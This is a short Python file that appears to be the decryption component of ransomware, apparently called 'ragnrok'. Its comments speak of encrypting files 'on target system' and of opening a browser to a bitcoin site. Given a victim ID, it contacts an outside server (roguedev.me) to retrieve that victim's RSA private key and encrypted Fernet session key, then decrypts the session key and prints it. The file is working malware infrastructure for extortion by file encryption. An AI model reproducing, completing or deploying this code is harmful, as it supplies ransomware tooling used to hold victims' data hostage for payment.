import os
from Crypto.PublicKey import RSA
from Crypto.Cipher import AES, PKCS1_OAEP
import base64
from cryptography.fernet import Fernet # encrypt/decrypt files on target system
import webbrowser # to load webbrowser to go to specific website eg bitcoin
import sys
import requests
import urllib.parse




def decrypt():

	#enc_fernet_key = sys.argv[1]

	getId = sys.argv[1]

	url = 'http://roguedev.me/api/ragnrok/{}'.format(getId)


	response = requests.get(url)

	private_key = response.json()['private_key']

	
	private_key = bytes(private_key, 'utf-8')

	# private_key = private_key.replace(b'\\n', b'\n')

	private_key = private_key.decode('unicode-escape').encode('ISO-8859-1')

	enc_fernet_key = response.json()['enc_fernet_key']
	
	enc_fernet_key = bytes(enc_fernet_key, 'utf-8')

	enc_fernet_key = enc_fernet_key.decode('unicode-escape').encode('ISO-8859-1')
   
	
	#Private RSA key
	rsa_import = RSA.importKey(private_key)
	# Private decrypter
	private_crypter = PKCS1_OAEP.new(rsa_import)
	# Decrypted session key
	dec_fernet_key = private_crypter.decrypt(enc_fernet_key)



	print(dec_fernet_key.decode('utf-8'))


decrypt()
